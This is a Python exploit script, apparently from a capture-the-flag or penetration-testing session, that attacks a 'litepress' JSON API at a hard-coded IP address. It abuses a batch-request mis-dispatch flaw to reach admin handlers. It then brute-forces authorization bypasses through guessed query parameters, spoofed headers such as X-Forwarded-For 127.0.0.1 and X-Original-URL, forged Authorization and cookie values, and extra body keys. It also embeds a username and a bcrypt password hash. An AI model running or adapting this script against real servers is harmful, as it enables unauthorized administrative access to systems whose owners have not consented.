# -*- coding: utf-8 -*-
"""Outer-request context sweep: does the admin handler read the OUTER request's
query / headers / body / cookie? Mis-dispatch makes slot1 (ping) run admin handler."""
import json, time, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
API = "/lp-json/lp/v2"
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"
BAD = "bad"


def batch(reqs, outer_query="", headers=None, body_extra=None):
    payload = {"requests": reqs}
    if body_extra:
        payload.update(body_extra)
    h = {"User-Agent": "Mozilla/5.0", "Connection": "close",
         "Content-Type": "application/json", "Accept": "*/*"}
    h.update(headers or {})
    for i in range(3):
        try:
            return requests.post(BASE + API + "/batch" + outer_query, headers=h,
                                 data=json.dumps(payload), timeout=30, allow_redirects=False)
        except Exception:
            time.sleep(0.6 * (i + 1))
    return None


def summarize(r):
    if r is None:
        return "CONN"
    try:
        j = r.json()
        parts = []
        for x in j.get("responses", []):
            b = x.get("body")
            s = json.dumps(b, ensure_ascii=False) if not isinstance(b, str) else b
            parts.append("%s:%s" % (x.get("status"), s[:110].replace("\n", " ")))
        return " | ".join(parts)
    except Exception:
        return "HTTP%s %s" % (r.status_code, r.text[:160].replace("\n", " "))


# slot1 runs the admin handler because handlers[1] comes from requests[2]
REQS = [{"path": BAD}, {"path": API + "/ping?x=1"}, {"path": API + "/admin/options"}]
REQS_STATS = [{"path": BAD}, {"path": API + "/ping?x=1"}, {"path": API + "/admin/stats"}]

print("=== baseline")
print("options:", summarize(batch(REQS)))
print("stats  :", summarize(batch(REQS_STATS)))

print()
print("=== A. outer query params (admin handler reads outer $_GET?)")
KEYS = ["secret", "token", "key", "sign", "sig", "auth", "admin", "internal", "debug",
        "lp_secret", "lp_token", "api_key", "apikey", "pass", "password", "user_pass",
        "user_login", "credential", "bypass", "is_admin", "role"]
VALS = ["1", "true", "admin", USER, HASH, "litepress"]
hits = 0
for k in KEYS:
    q = "?%s=%s" % (k, requests.utils.quote("1", safe=""))
    s = summarize(batch(REQS, q))
    if "403" not in s or s.count("403") == 0:
        hits += 1
        print("  HIT", k, "->", s)
for k in ("secret", "token", "key"):
    for v in VALS:
        q = "?%s=%s" % (k, requests.utils.quote(v, safe=""))
        s = summarize(batch(REQS, q))
        if s.split("|")[1].strip().startswith("200"):
            hits += 1
            print("  HIT2 %s=%s -> %s" % (k, v[:12], s))
print("  hits:", hits)

print()
print("=== B. outer headers")
HDRS = [
    {"X-LP-Internal": "1"}, {"X-LP-Admin": "1"}, {"X-Internal": "1"}, {"X-Trusted": "1"},
    {"X-Forwarded-For": "127.0.0.1"}, {"X-Real-IP": "127.0.0.1"}, {"Client-IP": "127.0.0.1"},
    {"X-Forwarded-Host": "localhost"}, {"X-Original-URL": API + "/admin/options"},
    {"X-Rewrite-URL": API + "/admin/options"},
    {"Authorization": "Bearer " + USER}, {"Authorization": "Basic " +
     __import__("base64").b64encode((USER + ":x").encode()).decode()},
    {"Cookie": "lp_admin=1; lp_auth=1; PHPSESSID=1; litepress_admin=" + USER},
    {"X-HTTP-Method-Override": "GET"}, {"Referer": BASE + "/admin"},
    {"X-Requested-With": "XMLHttpRequest"},
]
for h in HDRS:
    s = summarize(batch(REQS, "", headers=h))
    mark = "  " if "403" in s else "HIT"
    print("  %s %-46s %s" % (mark, list(h)[0][:44], s[:150]))

print()
print("=== C. extra top-level keys in batch body")
for extra in [{"secret": "1"}, {"secret": "admin"}, {"token": "1"}, {"internal": True},
              {"auth": True}, {"admin": True}, {"user_login": USER, "user_pass": HASH},
              {"debug": True}, {"is_admin": 1}]:
    s = summarize(batch(REQS, "", body_extra=extra))
    mark = "  " if "403" in s else "HIT"
    print("  %s %-40s %s" % (mark, json.dumps(extra, ensure_ascii=False)[:40], s[:150]))

print()
print("=== D. subrequest carries its own query/body but handler is admin (slot1)")
for q in ["?secret=1", "?secret=admin", "?secret=" + requests.utils.quote(HASH[:20], safe=""),
          "?token=1", "?debug=1", "?user_login=" + USER + "&user_pass=" + requests.utils.quote(HASH, safe="")]:
    for path in [API + "/ping" + q, API + "/tags" + q, API + "/posts" + q]:
        reqs = [{"path": BAD}, {"path": path}, {"path": API + "/admin/options"}]
        s = summarize(batch(reqs))
        mark = "  " if "403" in s else "HIT"
        print("  %s %-46s %s" % (mark, path.replace(API, "~")[:46], s[:140]))
